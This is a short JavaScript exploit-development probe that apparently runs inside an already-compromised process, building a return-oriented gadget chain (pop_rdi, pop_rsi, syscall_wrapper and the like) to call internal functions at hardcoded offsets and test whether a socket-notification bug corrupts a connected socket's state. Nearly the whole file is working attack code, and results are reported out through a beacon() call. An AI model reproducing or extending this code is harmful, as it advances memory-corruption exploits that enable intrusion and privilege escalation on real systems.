// probe246 — does notify's peer write corrupt a LIVE connected socket?
// socketpair B<->A, link24(A,B), register A, notify (sets A+0x76=4 and
// B+0x76=0xa5), then write(B) and shutdown(B).
// Normal: write=1, shut=0.  If +0x76 is so_state (SS_ISCONNECTED cleared by
// 0xa5): write=-1 ENOTCONN, shut=-1 ENOTCONN.
const IFX = 1;
let pair, msg, slot_w, slot_s;
function poc_prepare() {
  pair = malloc(16);
  for (let i = 0; i < 16; i++) write8(pair + i, 0);
  write32(pair + 8, 0xffffffff);
  msg = malloc(8);
  for (let i = 0; i < 8; i++) write8(msg + i, i === 0 ? 0x41 : 0);
  slot_w = malloc(8); slot_s = malloc(8);
  write32(slot_w, 0xdeadbeef); write32(slot_w + 4, 0xdeadbeef);
  write32(slot_s, 0xdeadbeef); write32(slot_s + 4, 0xdeadbeef);
  globalThis.PROBE_OUTPUTS = [];
}
function poc_run() {
  const T = native_context.targets;
  const b = Number(T.errno_fn) - OFFSETS.lk_errno;
  const MOV_EDI = native_context.module + 0x25b5a51;
  const NLC = b + 0x1d570;
  const SP = b + 0x1cb00;
  const calls = [];
  calls.push({ address: SP, args: [1, 1, 0, pair], tag: 'sp' });
  calls.push({ address: NLC, args: [-1, 0x20000024, pair, 12], tag: 'link' });
  calls.push({ address: NLC, args: [IFX, 0x20000003, pair + 4, 8], tag: 'reg' });
  calls.push({ address: NLC, args: [IFX, 0x20000010, msg, 4], tag: 'ntf' });
  calls.push({ raw: [T.pop_rdi, pair, MOV_EDI, T.pop_rsi, msg, T.pop_rdx, 1, T.pop_rax, 4, T.syscall_wrapper, T.pop_rdi, slot_w, T.store_rax], tag: 'write' });
  calls.push({ raw: [T.pop_rdi, pair, MOV_EDI, T.pop_rsi, 2, T.pop_rax, 134, T.syscall_wrapper, T.pop_rdi, slot_s, T.store_rax], tag: 'shut' });
  calls.push({ address: NLC, args: [IFX, 0x20000007, pair + 4, 8], tag: 'unreg' });
  calls.push({ address: T.errno_fn, args: [], tag: 'errno' });
  return calls;
}
function poc_done() { return true; }
function poc_finish() {
  const base = native_context.stage.backing;
  const g = (x) => stage_view.getUint32(x - base, true);
  beacon('P246', `pair=${g(pair)},${g(pair + 4)}|write=0x${g(slot_w).toString(16)}|shut=0x${g(slot_s).toString(16)}`);
}
